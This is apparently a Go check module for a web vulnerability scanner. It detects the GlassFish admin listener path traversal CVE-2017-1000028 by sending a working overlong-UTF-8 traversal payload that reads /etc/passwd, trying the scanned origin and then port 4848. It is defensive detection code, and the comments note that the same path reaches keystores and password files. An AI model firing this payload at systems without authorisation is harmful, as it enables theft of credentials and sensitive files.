package apps

import (
	"context"
	"net"
	"net/http"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(GlassFishTraversal{}) }

const ruleGlassFishTraversal = "app.glassfish.cve-2017-1000028"

// glassfishRead climbs out of the admin console's /theme/ resources with
// overlong UTF-8 dots (%c0%ae), which GlassFish 4.1 decodes as ".".
var glassfishRead = "/theme/META-INF/" + strings.Repeat("%c0%ae%c0%ae/", 10) + "etc/passwd"

// GlassFishTraversal checks GlassFish's admin listener for
// CVE-2017-1000028 (4.1 and earlier): its URL decoder takes overlong
// UTF-8 (%c0%ae) as a dot, so /theme/ resources climb to any file,
// without credentials: the domain's keystores and password files
// included.
//
// On GlassFish (its Server header), it requests /etc/passwd through that
// climb from the scanned origin and, when that isn't an admin listener
// (a 404), the admin listener's usual https://host:4848. A passwd line is the finding.
// Reads only. Validated on 4.1 and 5.1 in test/labs/glassfish.
type GlassFishTraversal struct{}

func (GlassFishTraversal) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.glassfish-traversal",
		Name: "GlassFish admin listener file read (CVE-2017-1000028)",
		Description: "On GlassFish, requests /etc/passwd from the admin listener (the scanned origin, and port 4848) " +
			"through /theme/META-INF/ and overlong UTF-8 dots (%c0%ae): the file means any file can be read. Reads only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "glassfish", "java", "traversal", "disclosure"},
		Rules:         []string{ruleGlassFishTraversal},
	}
}

func (GlassFishTraversal) Run(ctx context.Context, env *engine.Env) error {
	glassfish := false
	for _, ex := range pages(env) {
		if strings.Contains(ex.Response.Header.Get("Server"), "GlassFish") || strings.Contains(ex.Response.Header.Get("X-Powered-By"), "GlassFish") {
			glassfish = true
			break
		}
	}
	if !glassfish {
		return nil
	}
	// The scanned origin first; port 4848 only when the origin isn't an
	// admin listener (its /theme/ is a 404): on one, 4848 is likely
	// another server's.
	origins := []string{env.Target.Scheme + "://" + env.Target.Host}
	for i := 0; i < len(origins); i++ {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		origin := origins[i]
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, origin+"/", nil)
		if err != nil {
			return nil
		}
		req.URL.Opaque = glassfishRead // sent as written
		ex, err := env.HTTP.Do(req)
		if err != nil {
			continue
		}
		m := passwdLine.Find(ex.Body)
		if m == nil {
			if i == 0 && ex.Response.StatusCode == http.StatusNotFound && env.Target.Port() != "4848" {
				origins = append(origins, "https://"+net.JoinHostPort(env.Target.Hostname(), "4848"))
			}
			continue
		}
		ev := ex.Evidence()
		ev.Payload = glassfishRead
		ev.Highlight = string(m)
		ev.Data = map[string]string{"listener": origin,
			"shown": "/etc/passwd was served from the admin listener's /theme/ resources through overlong UTF-8 dots"}
		env.Emit(finding.Finding{RuleID: ruleGlassFishTraversal, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: origin + "/theme/", Method: http.MethodGet, Parameter: "path", ParameterIn: "path"},
			Evidence: ev})
		return nil
	}
	return nil
}
